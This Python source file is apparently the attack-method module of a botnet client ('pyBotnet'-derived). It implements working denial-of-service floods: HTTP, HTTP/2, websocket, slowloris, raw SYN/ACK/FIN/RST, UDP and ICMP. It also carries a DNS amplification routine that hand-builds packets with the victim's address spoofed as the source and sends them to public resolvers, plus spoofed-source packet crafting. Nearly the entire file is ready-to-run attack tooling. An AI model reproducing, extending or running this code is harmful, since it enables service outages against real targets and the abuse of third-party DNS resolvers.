"""Attack surfaces + the method registry.

Every flood method is ``async def(ctx)`` where *ctx* (:class:`AttackContext`)
gives the method the parsed target, its options, a ``record()`` callback,
the shared stop event, the rate-limit bucket, the adaptive window and a
per-attack resource cache. Registration goes through the :func:`method`
decorator::

    @method("GET")
    async def get_flood(ctx): ...

    @method("SLOWLORIS", persistent=True)   # owns its admission loop
    async def slowloris_flood(ctx): ...

*per-request* methods are invoked once per request by the engine's worker
pool (the engine counts ``sent``, times the call and handles timeouts).
*persistent* methods run until the stop event and call ``ctx.record()``
themselves per request unit (an H2 stream, a websocket message, a held
slowloris socket, an MC login).

Built-ins mirror (and extend) pyBotnet's client surfaces:

* ``GET/POST/PUT/DELETE/HEAD`` — aiohttp keep-alive pool
  (``TCPConnector(limit=0, limit_per_host=…)``), custom headers/body/query,
  cache-bust ``?_=rand``, range.
* ``H2`` — the ``h2`` library, MULTIPLEXED over ONE connection (pyBotnet's
  H2RESET re-established TLS+h2 per request; this does not).
* ``WS`` — aiohttp websocket flood.
* ``SLOWLORIS`` — held sockets, partial headers + keep-alive header ~10 s.
* ``SYN/ACK/FIN/RST/TCP/CONNECT`` — TCP churn; scapy raw flags when root is
  available, connect-based otherwise.
* ``UDP`` / ``ICMP`` / ``DNS`` — sock_sendto / scapy / scapy DNS
  amplification with spoofed src (graceful non-root fallbacks).
* ``CUSTOM`` — scapy Ether/IP/TCP/UDP/ICMP/DNS crafting, flag combos,
  payloads, random/spoofed source subnets.

Plugins in ``client/plugins/`` register more (see :mod:`client.plugins.minecraft`).
"""
from __future__ import annotations

import asyncio
import ipaddress
import random
import socket
import struct
import string
import time
import urllib.parse
from dataclasses import dataclass
from typing import Any, Callable, Optional
from urllib.parse import urlparse

import aiohttp
import h2.config
import h2.connection
import h2.events

from core import get_logger

_logger = get_logger("client.engine")


# --------------------------------------------------------------------------- #
# Registry
# --------------------------------------------------------------------------- #
@dataclass
class MethodSpec:
    name: str
    fn: Callable[[Any], Any]
    persistent: bool = False


_REGISTRY: dict[str, MethodSpec] = {}


def register_method(name: str, fn, persistent: bool = False):
    """Register *fn* as attack method *name*; returns *fn* (decorator-safe)."""
    key = name.upper()
    _REGISTRY[key] = MethodSpec(name=key, fn=fn, persistent=persistent)
    return fn


def method(name: str, *, persistent: bool = False):
    """Decorator form: ``@method("GET")`` / ``@method("WS", persistent=True)``."""

    def deco(fn):
        register_method(name, fn, persistent=persistent)
        return fn

    return deco


def list_methods() -> list[str]:
    return sorted(_REGISTRY)


def get_method(name: str) -> MethodSpec:
    try:
        return _REGISTRY[name.upper()]
    except KeyError:
        raise KeyError(
            f"unknown method {name!r} (have: {', '.join(list_methods())})"
        ) from None


# --------------------------------------------------------------------------- #
# Target parsing + attack context
# --------------------------------------------------------------------------- #
@dataclass
class Target:
    host: str
    port: int
    scheme: str = "http"
    path: str = "/"
    query: str = ""
    port_explicit: bool = False

    @property
    def netloc(self) -> str:
        return f"{self.host}:{self.port}" if self.port_explicit else self.host


def parse_target(
    url: str, *, default_scheme: str = "http", default_port: Optional[int] = None
) -> Target:
    """Parse ``http://host:port/path?query`` or bare ``host[:port][/path]``."""
    url = (url or "").strip()
    if not url:
        raise ValueError("empty target")
    if "://" not in url:
        url = f"{default_scheme}://{url}"
    parsed = urlparse(url)
    scheme = (parsed.scheme or default_scheme).lower()
    host = parsed.hostname or "127.0.0.1"
    explicit = parsed.port is not None
    if default_port is not None and not explicit:
        port = default_port
    else:
        port = parsed.port or (443 if scheme == "https" else 80)
    path = parsed.path or "/"
    query = parsed.query or ""
    return Target(
        host=host, port=port, scheme=scheme, path=path, query=query,
        port_explicit=explicit,
    )


class AttackContext:
    """Everything a method coroutine sees for one attack."""

    def __init__(
        self,
        *,
        attack_id: str,
        method: str,
        target: Target,
        options: dict,
        stop: asyncio.Event,
        window,
        bucket,
        metrics,
        resources,
        concurrency: int,
        record: Callable,
    ):
        self.attack_id = attack_id
        self.method = method
        self.target = target
        self.options = options
        self.stop = stop
        self.window = window
        self.bucket = bucket
        self.metrics = metrics
        self.resources = resources
        self.concurrency = concurrency
        #: ``record(latency_ms=None, ok=True, bytes_in=0, bytes_out=0,
        #:           timed_out=False)`` — the engine's metrics + AIMD feed.
        self.record = record
        # engine-maintained per-request state
        self.elapsed_ms = 0.0
        self.ok = True
        self.error: Optional[BaseException] = None
        self._recorded = False

    # convenience passthroughs
    @property
    def scheme(self) -> str:
        return self.target.scheme

    @property
    def host(self) -> str:
        return self.target.host

    @property
    def port(self) -> int:
        return self.target.port

    @property
    def path(self) -> str:
        return self.target.path

    @property
    def netloc(self) -> str:
        return self.target.netloc

    def __repr__(self) -> str:  # pragma: no cover
        return (
            f"<AttackContext {self.method} {self.target.host}:{self.target.port}"
            f"{self.target.path}>"
        )


# --------------------------------------------------------------------------- #
# Shared helpers
# --------------------------------------------------------------------------- #
# The same six user agents pyBotnet's NetworkUtilities cycled through.
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/115.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/114.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/16.3",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/604.1 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 Chrome/114.0 Mobile Safari/537.36",
)


def _random_ua() -> str:
    return random.choice(_USER_AGENTS)


def _rand_body(length: int = 256) -> str:
    return "".join(random.choices(string.ascii_letters + string.digits, k=length))


_SCAPY: dict[str, Any] = {"state": None}


def _scapy_ok() -> bool:
    """Probe raw-socket scapy once; cache the answer (root may be missing)."""
    if _SCAPY["state"] is None:
        try:
            from scapy.all import IP, TCP, send

            send(IP(dst="127.0.0.1") / TCP(dport=1), verbose=0)
            _SCAPY["state"] = True
        except Exception:
            _SCAPY["state"] = False
            _logger.warning(
                "scapy raw sockets unavailable (need root?) — "
                "packet methods fall back to connect/UDP-based floods"
            )
    return bool(_SCAPY["state"])


def _random_src(mode: str) -> str:
    """Source IP for crafted packets: 'random' or a CIDR like '10.0.0.0/8'."""
    try:
        if "/" in mode:
            net = ipaddress.ip_network(mode, strict=False)
            return str(net.network_address + random.randrange(net.num_addresses))
        while True:
            candidate = (
                f"{random.randrange(1, 224)}.{random.randrange(256)}"
                f".{random.randrange(256)}.{random.randrange(1, 256)}"
            )
            if not ipaddress.ip_address(candidate).is_private:
                return candidate
    except ValueError:
        return "10.0.0.1"


def _build_url(ctx: AttackContext, path: Optional[str] = None,
               query: Optional[dict] = None) -> str:
    t = ctx.target
    opts = ctx.options
    path = path or opts.get("path") or t.path
    parts: list[str] = []
    if t.query:
        parts.append(t.query)
    if query:
        parts.append(urllib.parse.urlencode(query))
    if opts.get("cache_bust"):
        parts.append(f"_={random.randrange(1 << 30)}")
    qs = "&".join(p for p in parts if p)
    url = f"{t.scheme}://{t.netloc}{path}"
    return f"{url}?{qs}" if qs else url


# --------------------------------------------------------------------------- #
# HTTP/1.1 — GET / POST / PUT / DELETE / HEAD (aiohttp keep-alive pool)
# --------------------------------------------------------------------------- #
async def _make_session(ctx: AttackContext) -> aiohttp.ClientSession:
    connector = aiohttp.TCPConnector(
        limit=0, limit_per_host=max(ctx.concurrency, 100)
    )
    timeout = aiohttp.ClientTimeout(
        total=float(ctx.options.get("timeout", 10)), connect=5
    )
    return aiohttp.ClientSession(timeout=timeout, connector=connector)


def _http_headers(ctx: AttackContext) -> dict:
    headers = {
        "User-Agent": _random_ua(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
    }
    headers.update(ctx.options.get("headers") or {})
    rng = ctx.options.get("range")
    if rng:
        headers["Range"] = rng
    return headers


def _register_http_methods() -> None:
    for name in ("GET", "POST", "PUT", "DELETE", "HEAD"):

        def make(m: str):
            async def fn(ctx: AttackContext) -> None:
                sess = await ctx.resources.get(
                    "session",
                    lambda: _make_session(ctx),
                    closer=lambda s: s.close(),
                )
                url = _build_url(ctx)
                headers = _http_headers(ctx)
                body = None
                if m in ("POST", "PUT") or ctx.options.get("body"):
                    body = ctx.options.get("body") or _rand_body(
                        int(ctx.options.get("body_size", 256))
                    )
                    headers.setdefault(
                        "Content-Type",
                        "application/x-www-form-urlencoded; charset=utf-8",
                    )
                t0 = time.perf_counter()
                async with sess.request(m, url, headers=headers, data=body, ssl=False) as resp:
                    data = await resp.read()
                ms = (time.perf_counter() - t0) * 1000.0
                bytes_out = len(url.encode()) + len(body or "") + sum(
                    len(k) + len(str(v)) for k, v in headers.items()
                )
                ctx.record(
                    ms,
                    ok=resp.status < 400,
                    bytes_in=len(data),
                    bytes_out=bytes_out,
                )

            return fn

        register_method(name, make(name))


_register_http_methods()


# --------------------------------------------------------------------------- #
# H2 — multiplexed over ONE connection (the anti-H2RESET)
# --------------------------------------------------------------------------- #
class _H2Stream:
    __slots__ = ("future", "status", "bytes_in")

    def __init__(self, future):
        self.future = future
        self.status = 0
        self.bytes_in = 0
        # A worker may abandon its future (wait_for timeout / cancel); make
        # sure a later exception on it is never "never retrieved" noise.
        future.add_done_callback(_swallow_future_exception)


def _swallow_future_exception(fut):
    if not fut.cancelled():
        try:
            fut.exception()
        except Exception:
            pass


class H2ConnectionPool:
    """ONE multiplexed HTTP/2 connection for the whole attack.

    pyBotnet's ``H2RapidReset`` opened a fresh TLS+TCP connection, wrote the
    h2 preface, built a fresh ``H2Connection``, sent headers and instantly
    RST the stream — per request. This pool keeps a single connection alive
    and multiplexes every stream over it.
    """

    def __init__(self, host: str, port: int, scheme: str = "http"):
        self._host = host
        self._port = port
        self._scheme = scheme
        self._streams: dict[int, _H2Stream] = {}
        self._reader: Optional[asyncio.StreamReader] = None
        self._writer: Optional[asyncio.StreamWriter] = None
        self.h2: Optional[h2.connection.H2Connection] = None
        self._task: Optional[asyncio.Task] = None
        self.dead = False

    async def open(self) -> "H2ConnectionPool":
        ssl_ctx = None
        if self._scheme == "https":
            import ssl

            ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE
        self._reader, self._writer = await asyncio.open_connection(
            self._host, self._port, ssl=ssl_ctx
        )
        self.h2 = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=True)
        )
        # Advertise a large receive window: the pool multiplexes every stream
        # over ONE connection, so the 64 KiB default flow-control window is
        # exhausted by a few dozen multiplexed responses before the peer's
        # WINDOW_UPDATEs arrive.
        self.h2.local_settings.initial_window_size = 1 << 20
        self.h2.initiate_connection()
        self._writer.write(self.h2.data_to_send())
        await self._writer.drain()
        self._task = asyncio.create_task(self._read_loop())
        return self

    async def _read_loop(self) -> None:
        assert self._reader is not None and self.h2 is not None
        try:
            while True:
                data = await self._reader.read(65536)
                if not data:
                    break
                for ev in self.h2.receive_data(data):
                    sid = getattr(ev, "stream_id", None)
                    if isinstance(ev, h2.events.ResponseReceived):
                        st = self._streams.get(sid)
                        if st is not None:
                            for k, v in ev.headers:
                                if (k if isinstance(k, bytes) else k.encode()) == b":status":
                                    st.status = int(v)
                    elif isinstance(ev, h2.events.DataReceived):
                        st = self._streams.get(sid)
                        if st is not None:
                            st.bytes_in += len(ev.data)
                            self.h2.acknowledge_received_data(
                                ev.flow_controlled_length, sid
                            )
                    elif isinstance(ev, h2.events.StreamEnded):
                        st = self._streams.pop(sid, None)
                        if st is not None and not st.future.done():
                            st.future.set_result((st.status, st.bytes_in))
                    elif isinstance(ev, h2.events.StreamReset):
                        st = self._streams.pop(sid, None)
                        if st is not None and not st.future.done():
                            st.future.set_exception(
                                ConnectionError(f"h2 stream {sid} reset")
                            )
                out = self.h2.data_to_send()
                if out and self._writer is not None:
                    self._writer.write(out)
                    await self._writer.drain()
        except (ConnectionError, OSError):
            pass
        finally:
            self.dead = True
            for st in self._streams.values():
                if not st.future.done():
                    st.future.set_exception(ConnectionError("h2 connection lost"))
            self._streams.clear()

    async def request(self, headers) -> tuple[int, int]:
        """Open one stream on the shared connection; returns (status, bytes)."""
        assert self.h2 is not None and self._writer is not None
        if self.dead:
            raise ConnectionError("h2 connection lost")
        sid = self.h2.get_next_available_stream_id()
        st = _H2Stream(asyncio.get_running_loop().create_future())
        self._streams[sid] = st
        # GET-style request: headers ARE the whole request (END_STREAM).
        self.h2.send_headers(sid, headers, end_stream=True)
        out = self.h2.data_to_send()
        if out:
            self._writer.write(out)
            await self._writer.drain()
        return await st.future

    async def close(self) -> None:
        self.dead = True
        if self._task is not None:
            self._task.cancel()
            try:
                await self._task
            except (asyncio.CancelledError, Exception):
                pass
        if self._writer is not None:
            try:
                self._writer.close()
                await self._writer.wait_closed()
            except (OSError, ConnectionError):
                pass


@method("H2", persistent=True)
async def h2_flood(ctx: AttackContext) -> None:
    """Multiplexed HTTP/2 streams over a single connection.

    If the shared connection drops (server reset, flow-control stall,
    network blip) the pool is marked dead, discarded and a fresh one is
    opened — the attack self-heals instead of dying with its first
    connection.
    """
    async def _pool():
        return await ctx.resources.get(
            "h2pool",
            lambda: H2ConnectionPool(ctx.host, ctx.port, ctx.scheme).open(),
            closer=lambda p: p.close(),
        )

    pool = await _pool()
    path = ctx.target.path
    if ctx.target.query or ctx.options.get("cache_bust"):
        extra = []
        if ctx.target.query:
            extra.append(ctx.target.query)
        if ctx.options.get("cache_bust"):
            extra.append(f"_={random.randrange(1 << 30)}")
        path += "?" + "&".join(extra)
    headers = [
        (b":method", b"GET"),
        (b":path", path.encode()),
        (b":scheme", ctx.scheme.encode()),
        (b":authority", ctx.netloc.encode()),
    ]
    for k, v in (ctx.options.get("headers") or {}).items():
        headers.append((k.encode(), str(v).encode()))
    req_len = sum(len(k) + len(v) for k, v in headers) + len(path)
    timeout = float(ctx.options.get("timeout", 10))
    while not ctx.stop.is_set():
        if pool.dead:
            await ctx.resources.discard("h2pool")
            pool = await _pool()
            continue
        if not await ctx.window.acquire(ctx.stop):
            break
        await ctx.bucket.acquire(ctx.stop)
        t0 = time.perf_counter()
        try:
            status, bytes_in = await asyncio.wait_for(
                pool.request(headers), timeout=timeout
            )
            ctx.record(
                (time.perf_counter() - t0) * 1000.0,
                ok=status < 400,
                bytes_in=bytes_in,
                bytes_out=req_len,
            )
        except asyncio.TimeoutError:
            ctx.record(
                (time.perf_counter() - t0) * 1000.0,
                ok=False,
                timed_out=True,
                bytes_out=req_len,
            )
        except Exception:
            ctx.record(
                (time.perf_counter() - t0) * 1000.0, ok=False, bytes_out=req_len
            )
        finally:
            await ctx.window.release()


# --------------------------------------------------------------------------- #
# WS — aiohttp websocket flood
# --------------------------------------------------------------------------- #
@method("WS", persistent=True)
async def ws_flood(ctx: AttackContext) -> None:
    """Websocket flood: connect, echo messages, reconnect (pyBotnet-style).

    The aiohttp session is cached per attack (connector + DNS reuse across
    reconnects) and each message is window-gated like an h2 stream, so the
    AIMD window and the inflight gauge reflect real request pressure."""
    opts = ctx.options
    path = opts.get("path", "/ws")
    scheme = "wss" if ctx.scheme == "https" else "ws"
    url = f"{scheme}://{ctx.netloc}{path}"
    per_conn = int(opts.get("messages_per_connection", 10))
    recv_timeout = float(opts.get("timeout", 5))
    while not ctx.stop.is_set():
        try:
            session = await ctx.resources.get(
                "ws-session",
                lambda: _make_session(ctx),
                closer=lambda s: s.close(),
            )
            async with session.ws_connect(url, timeout=recv_timeout) as ws:
                for _ in range(per_conn):
                    if ctx.stop.is_set():
                        break
                    msg = _rand_body(int(opts.get("body_size", 256)))
                    if not await ctx.window.acquire(ctx.stop):
                        break
                    t0 = time.perf_counter()
                    try:
                        await ws.send_str(msg)
                        resp = await ws.receive(timeout=recv_timeout)
                    finally:
                        await ctx.window.release()
                    ms = (time.perf_counter() - t0) * 1000.0
                    ok = resp.type in (
                        aiohttp.WSMsgType.TEXT,
                        aiohttp.WSMsgType.BINARY,
                    )
                    ctx.record(
                        ms,
                        ok=ok,
                        bytes_in=len(resp.data or ""),
                        bytes_out=len(msg.encode()),
                    )
        except Exception:
            # Connection-level failure: drop the cached session so the next
            # iteration rebuilds it (a dead session never recovers), and
            # count one failed request unit.
            await ctx.resources.discard("ws-session")
            ctx.record(0.0, ok=False)


# --------------------------------------------------------------------------- #
# SLOWLORIS — held sockets + keep-alive headers
# --------------------------------------------------------------------------- #
@method("SLOWLORIS", persistent=True)
async def slowloris_flood(ctx: AttackContext) -> None:
    """Hold a socket with partial headers; drip a keep-alive header ~10 s."""
    loop = asyncio.get_running_loop()
    t = ctx.target
    keepalive_s = float(ctx.options.get("keepalive_s", 10))
    connect_s = float(ctx.options.get("connect_timeout", 5))
    while not ctx.stop.is_set():
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setblocking(False)
        try:
            t0 = time.perf_counter()
            # A half-open target must not hold a worker forever: bound the
            # connect phase (the drip-keep-alive phase is unbounded by design).
            await asyncio.wait_for(
                loop.sock_connect(sock, (t.host, t.port)), timeout=connect_s
            )
            headers = (
                f"GET {t.path} HTTP/1.1\r\n"
                f"Host: {t.netloc}\r\n"
                f"User-Agent: {_random_ua()}\r\n"
                f"Accept: */*\r\n"
                f"X-A: "
            ).encode()
            await loop.sock_sendall(sock, headers)
            ctx.record((time.perf_counter() - t0) * 1000.0, ok=True,
                       bytes_out=len(headers))
            while not ctx.stop.is_set():
                try:
                    await asyncio.wait_for(ctx.stop.wait(), timeout=keepalive_s)
                except asyncio.TimeoutError:
                    pass
                if ctx.stop.is_set():
                    break
                partial = f"X-Keep-Alive: {random.randint(1, 9999)}\r\n".encode()
                try:
                    await loop.sock_sendall(sock, partial)
                except OSError:
                    break
        except Exception:
            ctx.record(0.0, ok=False)
        finally:
            try:
                sock.close()
            except OSError:
                pass


# --------------------------------------------------------------------------- #
# TCP churn — SYN / ACK / FIN / RST / TCP / CONNECT
# --------------------------------------------------------------------------- #
def _register_tcp_methods() -> None:
    flag_map = {"SYN": "S", "ACK": "A", "FIN": "F", "RST": "R", "TCP": "S"}
    for name, flag in flag_map.items():

        def make(fl: str):
            async def fn(ctx: AttackContext) -> None:
                t = ctx.target
                size = int(ctx.options.get("size", 0))
                if _scapy_ok():
                    from scapy.all import IP, TCP, Raw, send

                    pkt = IP(dst=t.host) / TCP(
                        dport=t.port,
                        flags=fl,
                        sport=random.randrange(1024, 65535),
                    )
                    if size:
                        pkt = pkt / Raw(load=bytes(
                            random.randrange(32, 127) for _ in range(size)
                        ))
                    t0 = time.perf_counter()
                    try:
                        send(pkt, verbose=0)
                        ctx.record(
                            max((time.perf_counter() - t0) * 1000.0, 0.01),
                            ok=True,
                            bytes_out=len(pkt),
                        )
                        return
                    except Exception:
                        pass  # fall through to connect churn
                # connect-based churn (pyBotnet L4Async._send_tcp_async)
                t0 = time.perf_counter()
                try:
                    _reader, writer = await asyncio.open_connection(t.host, t.port)
                    if fl:
                        writer.write(fl.encode())
                    await writer.drain()
                    hold = float(ctx.options.get("hold_ms", 0.0))
                    if hold > 0:
                        await asyncio.sleep(hold / 1000.0)
                    writer.close()
                    await writer.wait_closed()
                    ctx.record(
                        (time.perf_counter() - t0) * 1000.0, ok=True,
                        bytes_out=len(fl),
                    )
                except Exception:
                    ctx.record(0.0, ok=False)

            return fn

        register_method(name, make(flag))

    @method("CONNECT")
    async def connect_flood(ctx: AttackContext) -> None:
        """Pure connect churn: open + close, no payload."""
        t = ctx.target
        t0 = time.perf_counter()
        try:
            _reader, writer = await asyncio.open_connection(t.host, t.port)
            hold = float(ctx.options.get("hold_ms", 0.0))
            if hold > 0:
                # sub-ms connect/close churn trips a ~1 s SYN-retransmit
                # wave on this box that swamps the tail stats; holding a
                # few ms collapses it (bench --hold-ms).
                await asyncio.sleep(hold / 1000.0)
            writer.close()
            await writer.wait_closed()
            ctx.record((time.perf_counter() - t0) * 1000.0, ok=True)
        except Exception:
            ctx.record(0.0, ok=False)


_register_tcp_methods()


# --------------------------------------------------------------------------- #
# UDP / ICMP / DNS
# --------------------------------------------------------------------------- #
def _new_udp_socket() -> socket.socket:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    return sock


async def _udp_socket(ctx: AttackContext) -> socket.socket:
    """One cached, attack-scoped UDP socket shared by every worker.

    UDP methods used to open (and close) a socket per request — at 100+
    workers that is hundreds of syscalls a second for nothing. The cache is
    per attack, so cleanup rides on the engine's resource teardown.
    """
    return await ctx.resources.get(
        "udp-sock",
        _new_udp_socket,
        closer=lambda s: s.close(),
    )


@method("UDP", persistent=True)
async def udp_flood(ctx: AttackContext) -> None:
    """Datagram flood: one non-blocking sendto per unit, rate-gated
    (pyBotnet L4Async._send_udp). Persistent so *sent* counts datagrams,
    the token bucket actually limits the flood, and the engine's AIMD
    window tracks real worker pressure instead of one long-lived
    pseudo-request. ``burst`` datagrams per yield keeps per-datagram
    overhead (future + metrics) off the hot path."""
    payload = ctx.options.get("payload", b"hello")
    if isinstance(payload, str):
        payload = payload.encode()
    sock = await _udp_socket(ctx)
    addr = (ctx.host, ctx.port)
    # Burst: send K datagrams per event-loop yield. The cached socket is
    # non-blocking, so a direct sendto is a plain syscall — no future per
    # datagram — and one yield per burst keeps timers and other attacks
    # scheduled. ``burst`` is tunable via options (default 16).
    burst = max(1, int(ctx.options.get("burst", 16)))
    rate = ctx.bucket.rate
    while not ctx.stop.is_set():
        sent = 0
        total = 0
        for _ in range(burst):
            # Rate gate first: with rate=0 this is free, with a rate it paces
            # the whole worker pool through one shared token bucket.
            if rate > 0:
                await ctx.bucket.acquire(ctx.stop)
            try:
                sock.sendto(payload, addr)
                sent += 1
                total += len(payload)
            except OSError:
                ctx.record(0.0, ok=False)
                await asyncio.sleep(0.05)
                break
        if sent:
            ctx.record(0.01, ok=True, bytes_out=total, units=sent)
        # Non-blocking UDP sends resolve instantly; without this yield the
        # loop would never suspend and would starve the event loop (timers,
        # dispatcher, other attacks).
        await asyncio.sleep(0)


@method("ICMP")
async def icmp_flood(ctx: AttackContext) -> None:
    """Scapy ICMP echo; UDP fallback when raw sockets are unavailable."""
    t = ctx.target
    if _scapy_ok():
        from scapy.all import IP, ICMP, send

        pkt = IP(dst=t.host) / ICMP()
        t0 = time.perf_counter()
        try:
            send(pkt, verbose=0)
            ctx.record(
                max((time.perf_counter() - t0) * 1000.0, 0.01),
                ok=True,
                bytes_out=len(pkt),
            )
            return
        except Exception:
            pass
    # graceful fallback: a UDP datagram standing in for the ping
    loop = asyncio.get_running_loop()
    sock = await _udp_socket(ctx)
    try:
        await loop.sock_sendto(sock, b"icmp-fallback", (t.host, t.port))
        ctx.record(0.01, ok=True, bytes_out=13)
    except OSError:
        ctx.record(0.0, ok=False)


_QTYPE_IDS = {"A": 1, "AAAA": 28, "MX": 15, "TXT": 16, "CNAME": 5}


def _dns_query_bytes(qname: str, qtype: str = "A") -> bytes:
    import struct

    q = b"".join(
        bytes([len(label)]) + label.encode() for label in qname.split(".")
    ) + b"\x00"
    header = struct.pack(
        ">HHHHHH", random.randrange(1 << 16), 0x0100, 1, 0, 0, 0
    )
    return header + q + struct.pack(
        ">HH", _QTYPE_IDS.get(qtype, 1), 1
    )


def _ip_checksum(hdr: bytes) -> int:
    s = 0
    for i in range(0, len(hdr), 2):
        s = (s + (hdr[i] << 8) + hdr[i + 1]) & 0xFFFF
    s = (s >> 16) + (s & 0xFFFF)
    return ~s & 0xFFFF


def _ip_udp_datagram(src: str, dst: str, sport: int, dport: int,
                     payload: bytes) -> bytes:
    """Hand-built IPv4/UDP datagram — scapy's layer stack costs ~10 us per
    packet, which is the whole budget of a DNS query at flood rate."""
    udp_len = 8 + len(payload)
    ip = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 20 + udp_len, random.randrange(1 << 16),
        0, 64, 17, 0,
        socket.inet_aton(src), socket.inet_aton(dst),
    )
    ck = _ip_checksum(ip)
    ip = ip[:10] + struct.pack("!H", ck) + ip[12:]
    udp = struct.pack("!HHHH", sport, dport, udp_len, 0)
    return ip + udp + payload


@method("DNS", persistent=True)
async def dns_flood(ctx: AttackContext) -> None:
    """DNS amplification: hand-built queries to resolvers, spoofed src.

    Persistent + bursted like UDP: the IP/UDP/DNS bytes are packed with
    struct (with a real IP checksum) and sent with a plain sendto, so one
    query costs ~2 us instead of scapy's ~12. scapy stays in CUSTOM for
    full packet crafting."""
    opts = ctx.options
    resolvers = opts.get("resolvers") or [
        ("8.8.8.8", 53),
        ("1.1.1.1", 53),
        ("9.9.9.9", 53),
        ("208.67.222.222", 53),
    ]
    qtypes = ["A", "AAAA", "MX", "TXT", "CNAME"]
    burst = max(1, int(opts.get("burst", 16)))
    rate = ctx.bucket.rate
    sock = await _udp_socket(ctx)
    while not ctx.stop.is_set():
        sent = 0
        total = 0
        for _ in range(burst):
            if rate > 0:
                await ctx.bucket.acquire(ctx.stop)
            qtype = random.choice(qtypes)
            domain = f"{random.randint(1, 999999)}.example.com"
            resolver_ip, resolver_port = random.choice(resolvers)
            src = (ctx.host if opts.get("spoof_src", True)
                   else _random_src("random"))
            pkt = _ip_udp_datagram(
                src, resolver_ip, random.randrange(1024, 65535),
                resolver_port, _dns_query_bytes(domain, qtype),
            )
            try:
                sock.sendto(pkt, (resolver_ip, resolver_port))
                sent += 1
                total += len(pkt)
            except OSError:
                ctx.record(0.0, ok=False)
                await asyncio.sleep(0.05)
                break
        if sent:
            ctx.record(0.01, ok=True, bytes_out=total, units=sent)
        await asyncio.sleep(0)


# --------------------------------------------------------------------------- #
# CUSTOM — scapy packet crafting
# --------------------------------------------------------------------------- #
@method("CUSTOM")
async def custom_flood(ctx: AttackContext) -> None:
    """Crafted packets: options ``proto`` (tcp/udp/icmp/dns), ``flags``,
    ``size``, ``src`` ('random' or a CIDR like '10.0.0.0/8'), ``payload``."""
    opts = ctx.options
    proto = str(opts.get("proto", "tcp")).lower()
    flags = str(opts.get("flags", "SA"))
    size = int(opts.get("size", 64))
    src_mode = str(opts.get("src", "random"))
    t = ctx.target

    if not _scapy_ok():
        # graceful fallback: one UDP datagram per request
        loop = asyncio.get_running_loop()
        payload = opts.get("payload")
        if isinstance(payload, str):
            payload = payload.encode()
        elif payload is None:
            payload = b"x" * size
        sock = await _udp_socket(ctx)
        try:
            await loop.sock_sendto(sock, payload, (t.host, t.port))
            ctx.record(0.01, ok=True, bytes_out=len(payload))
        except OSError:
            ctx.record(0.0, ok=False)
        return

    from scapy.all import DNS, DNSQR, ICMP, IP, Raw, TCP, UDP, send

    src = _random_src(src_mode)
    dst = t.host
    sport = random.randrange(1024, 65535)
    payload = opts.get("payload")
    if isinstance(payload, str):
        payload = payload.encode()
    if payload is None and size:
        payload = bytes(random.randrange(32, 127) for _ in range(size))

    if proto == "tcp":
        pkt = IP(src=src, dst=dst) / TCP(
            sport=sport, dport=t.port, flags=flags
        )
    elif proto == "udp":
        pkt = IP(src=src, dst=dst) / UDP(sport=sport, dport=t.port)
    elif proto == "icmp":
        pkt = IP(src=src, dst=dst) / ICMP()
    elif proto == "dns":
        pkt = (
            IP(src=src, dst=dst)
            / UDP(sport=sport, dport=53)
            / DNS(rd=1, qd=DNSQR(qname=f"{random.randint(1, 999999)}.example.com"))
        )
    else:
        pkt = IP(src=src, dst=dst) / TCP(sport=sport, dport=t.port, flags=flags)
    if payload and proto in ("tcp", "udp"):
        pkt = pkt / Raw(load=payload)

    t0 = time.perf_counter()
    try:
        send(pkt, verbose=0)
        ctx.record(
            max((time.perf_counter() - t0) * 1000.0, 0.01),
            ok=True,
            bytes_out=len(pkt),
        )
    except Exception:
        ctx.record(0.0, ok=False)
